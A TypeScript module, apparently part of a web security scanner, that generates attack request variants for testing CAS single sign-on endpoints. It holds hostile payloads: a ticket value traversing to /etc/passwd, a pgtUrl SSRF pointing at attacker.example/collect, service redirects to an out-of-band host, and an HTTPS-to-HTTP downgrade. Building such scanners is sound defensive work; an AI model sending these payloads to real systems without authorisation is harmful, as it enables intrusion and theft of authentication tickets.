import type { ComposeRequest } from '../../model'
import { withPath } from '../../bypass'

export type CasSubmodule =
    | 'auth::cas.ticket-replay'
    | 'auth::cas.long-lived-ticket'
    | 'auth::cas.login-csrf'
    | 'auth::cas.service-path-traversal'
    | 'auth::cas.service-origin-change'
    | 'auth::cas.pgturl-ssrf'
    | 'auth::cas.ticket-path-traversal'
    | 'auth::cas.renew-ignored'
    | 'auth::cas.gateway-leaks-auth'
    | 'auth::cas.ticket-validation-no-tls'

export const CAS_SUBMODULES: CasSubmodule[] = [
    'auth::cas.ticket-replay',
    'auth::cas.long-lived-ticket',
    'auth::cas.login-csrf',
    'auth::cas.service-path-traversal',
    'auth::cas.service-origin-change',
    'auth::cas.pgturl-ssrf',
    'auth::cas.ticket-path-traversal',
    'auth::cas.renew-ignored',
    'auth::cas.gateway-leaks-auth',
    'auth::cas.ticket-validation-no-tls'
]

export function casVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`)],
        ['CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`)]
    ]
}

export function casTicketReplay(request: ComposeRequest): [string, ComposeRequest][] {
    // Replay: preserve ticket verbatim
    return [['CAS: ticket replay', request]]
}

export function casLongLivedTicket(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: long-lived ticket', withPath(request, `${base}?ticket=ST-longlived&renew=true`)]]
}

export function casLoginCsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: login CSRF', withPath(request, `${base}?service=https://{{OUT-OF-BAND}}`)]]
}

export function casServicePathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'CAS: service path traversal',
            withPath(request, `${base}?service=https://example.com/../admin`)
        ]
    ]
}

export function casServiceOriginChange(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: service origin change', withPath(request, `${base}?service=https://{{OUT-OF-BAND}}/cb`)]
    ]
}

export function casPgtUrlSsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: pgtUrl SSRF', withPath(request, `${base}?pgtUrl=https://attacker.example/collect`)]
    ]
}

export function casTicketPathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: ticket path traversal', withPath(request, `${base}?ticket=../../etc/passwd`)]]
}

export function casRenewIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: renew ignored', withPath(request, `${base}?ticket=ST-fake&renew=true`)]]
}

export function casGatewayLeaksAuth(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: gateway leaks auth', withPath(request, `${base}?gateway=true`)]]
}

export function casTicketValidationNoTls(request: ComposeRequest): [string, ComposeRequest][] {
    const url = request.url.replace(/^https:/i, 'http:')
    return [['CAS: ticket validation without TLS', { ...request, url }]]
}

export function categorizedCasVariants(
    request: ComposeRequest,
    module: 'auth::cas' | CasSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: CasSubmodule) => module === 'auth::cas' || module === sub
    const allEnabled = module === 'auth::cas'
    const check = (sub: CasSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [CasSubmodule, () => [string, ComposeRequest][]][] = [
        ['auth::cas.ticket-replay', () => casTicketReplay(request)],
        ['auth::cas.long-lived-ticket', () => casLongLivedTicket(request)],
        ['auth::cas.login-csrf', () => casLoginCsrf(request)],
        ['auth::cas.service-path-traversal', () => casServicePathTraversal(request)],
        ['auth::cas.service-origin-change', () => casServiceOriginChange(request)],
        ['auth::cas.pgturl-ssrf', () => casPgtUrlSsrf(request)],
        ['auth::cas.ticket-path-traversal', () => casTicketPathTraversal(request)],
        ['auth::cas.renew-ignored', () => casRenewIgnored(request)],
        ['auth::cas.gateway-leaks-auth', () => casGatewayLeaksAuth(request)],
        ['auth::cas.ticket-validation-no-tls', () => casTicketValidationNoTls(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}
